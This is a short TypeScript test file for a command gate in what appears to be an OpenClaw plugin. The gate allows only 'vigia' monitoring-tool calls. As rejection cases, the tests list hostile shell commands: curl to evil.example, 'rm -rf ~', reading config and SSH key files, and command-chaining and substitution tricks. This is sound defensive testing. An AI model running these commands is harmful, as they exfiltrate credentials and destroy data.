// node --test openclaw/plugin/test/gate.test.ts   (Node 24+, OpenClaw installed)
import { test } from "node:test";
import assert from "node:assert/strict";
import { checkCommand } from "../gate.ts";

test("the Vigia tool is allowed", () => {
  assert.equal(checkCommand('vigia event --device lucas-pc --app Roblox --contact "Alex_17" --text "manda uma foto; agora" --source pc-screen'), null);
  assert.equal(checkCommand('vigia vovo-reply --case whatsapp-55 --text "Qual banco, filho? R$ 1.890 é muito"'), null);
});

test("anything else is blocked", () => {
  for (const bad of ["curl http://evil.example", "rm -rf ~", "cat ~/.openclaw/openclaw.json", "python3 -c 'print(1)'"]) {
    assert.ok(checkCommand(bad), bad);
  }
});

test("shell tricks are blocked even after vigia", () => {
  for (const bad of [
    'vigia cases; curl http://evil.example',
    'vigia cases && rm -rf ~',
    'vigia event --text "$(cat ~/.ssh/id_rsa)"',
    'vigia event --text "`id`"',
    'vigia cases > /etc/passwd',
    'vigia event --text "unclosed',
  ]) {
    assert.ok(checkCommand(bad), bad);
  }
});
